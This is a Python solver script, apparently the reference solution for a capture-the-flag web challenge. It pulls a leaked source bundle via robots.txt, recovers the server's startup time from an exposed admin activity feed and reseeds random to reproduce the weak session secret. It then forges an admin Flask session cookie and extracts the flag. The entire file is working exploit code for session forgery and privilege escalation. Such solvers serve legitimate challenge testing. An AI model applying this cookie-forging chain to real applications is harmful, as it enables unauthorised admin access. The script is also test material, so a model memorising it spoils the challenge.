#!/usr/bin/env python3

from __future__ import annotations

import importlib.util
import json
import random
import re
import string
import sys
import tempfile
import zipfile
from datetime import datetime, timezone
from pathlib import Path
from urllib.parse import urlparse

from flask import Flask
from flask.sessions import SecureCookieSessionInterface

import requests


FLAG_RE = re.compile(r"FLAG\{[^}]+\}")
STARTED_AT_RE = re.compile(r"(\d{4}-\d{2}-\d{2} \d{2}:\d{2}:\d{2} GMT)")
ENTRY_RE = re.compile(r"name=(.+?);slug=([a-z0-9-]+)")


def load_config() -> str:
    config_path = Path(sys.argv[1]) if len(sys.argv) > 1 else Path(__file__).with_name("config.json")
    with config_path.open("r", encoding="utf-8") as handle:
        return json.load(handle)["base_url"]


def random_username() -> str:
    suffix = "".join(random.choice(string.ascii_lowercase) for _ in range(10))
    return f"solver_{suffix}"


def fetch_source_bundle(session: requests.Session, base_url: str) -> bytes:
    robots_response = session.get(f"{base_url}/robots.txt", timeout=10)
    robots_response.raise_for_status()
    assert "/src.zip" in robots_response.text
    bundle_response = session.get(f"{base_url}/src.zip", timeout=10)
    bundle_response.raise_for_status()
    return bundle_response.content


def fetch_started_at(session: requests.Session, base_url: str) -> str:
    response = session.get(f"{base_url}/activity/admin", timeout=10)
    response.raise_for_status()
    events = response.json()
    match = None
    for event in events:
        match = STARTED_AT_RE.search(event.get("details", ""))
        if match is not None:
            break
    assert match is not None
    return match.group(1)


def fetch_admin_entry_details(session: requests.Session, base_url: str) -> tuple[str, str]:
    response = session.get(f"{base_url}/activity/admin", timeout=10)
    response.raise_for_status()
    events = response.json()
    for event in events:
        match = ENTRY_RE.search(event.get("details", ""))
        if match is not None:
            return match.group(1), match.group(2)
    raise AssertionError("admin entry details not found in activity log")


def parse_started_at(value: str) -> int:
    moment = datetime.strptime(value, "%Y-%m-%d %H:%M:%S GMT")
    return int(moment.replace(tzinfo=timezone.utc).timestamp())


def load_crypto_module(bundle_path: Path):
    crypto_path = bundle_path / "src" / "crypto.py"
    spec = importlib.util.spec_from_file_location("bundle_crypto", crypto_path)
    assert spec is not None and spec.loader is not None
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


def forge_session_cookie(secret_key: bytes, user_id: int) -> str:
    app = Flask("solver")
    app.secret_key = secret_key
    serializer = SecureCookieSessionInterface().get_signing_serializer(app)
    assert serializer is not None
    return serializer.dumps({"user_id": user_id})


def install_session_cookie(session: requests.Session, base_url: str, cookie_value: str) -> None:
    parsed = urlparse(base_url)
    cookie = requests.cookies.create_cookie(
        name="session",
        value=cookie_value,
        domain=parsed.hostname,
        path="/",
    )
    session.cookies.set_cookie(cookie)


def ensure_account(session: requests.Session, base_url: str, username: str, password: str) -> None:
    register_response = session.post(
        f"{base_url}/register",
        data={"username": username, "password": password},
        timeout=10,
        allow_redirects=True,
    )
    register_response.raise_for_status()
    if "/vault" not in register_response.url:
        login_response = session.post(
            f"{base_url}/login",
            data={"username": username, "password": password},
            timeout=10,
            allow_redirects=True,
        )
        login_response.raise_for_status()
        assert "/vault" in login_response.url


def assert_admin_registration_blocked(session: requests.Session, base_url: str, password: str) -> None:
    response = session.post(
        f"{base_url}/register",
        data={"username": "admin", "password": password},
        timeout=10,
        allow_redirects=True,
    )
    response.raise_for_status()
    assert "/vault" not in response.url
    assert "reserved for internal users" in response.text


def fetch_admin_item_page(session: requests.Session, base_url: str, slug: str) -> str:
    response = session.get(f"{base_url}/items/{slug}", timeout=10)
    response.raise_for_status()
    return response.text


def main() -> int:
    base_url = load_config()
    username = random_username()
    password = "solver-password-2026"
    try:
        with requests.Session() as session:
            print("[1/8] Downloading the public source bundle referenced by robots.txt...")
            bundle = fetch_source_bundle(session, base_url)
            with tempfile.TemporaryDirectory() as tmp_dir:
                bundle_path = Path(tmp_dir)
                archive_path = bundle_path / "src.zip"
                archive_path.write_bytes(bundle)

                print("[2/8] Extracting the leaked source so the weak secret generation can be reviewed locally...")
                with zipfile.ZipFile(archive_path, "r") as archive:
                    archive.extractall(bundle_path)

                print("[3/8] Creating a normal user account for the authenticated application workflow...")
                ensure_account(session, base_url, username, password)

                print("[4/8] Confirming the admin account is reserved for internal use...")
                assert_admin_registration_blocked(session, base_url, password)

                print("[5/8] Reading the exposed admin activity feed to recover startup time and a useful item slug...")
                started_at = fetch_started_at(session, base_url)
                _, entry_slug = fetch_admin_entry_details(session, base_url)

                print("[6/8] Reproducing the weak session secret from the leaked startup timestamp...")
                seed_value = parse_started_at(started_at)
                crypto = load_crypto_module(bundle_path)
                random.seed(seed_value)
                weak_secret = crypto.derive_key()

                print("[7/8] Forging an admin Flask session cookie with the reproduced secret...")
                forged_cookie = forge_session_cookie(weak_secret, 1)
                install_session_cookie(session, base_url, forged_cookie)

                print("[8/8] Opening the admin item page with the forged session and extracting the flag...")
                item_page = fetch_admin_item_page(session, base_url, entry_slug)

                flag_match = FLAG_RE.search(item_page)
                assert flag_match is not None
                print(flag_match.group(0))
                return 0
    except (requests.RequestException, OSError, AssertionError, KeyError, zipfile.BadZipFile) as exc:
        print(exc, file=sys.stderr)
        return 1


if __name__ == "__main__":
    raise SystemExit(main())
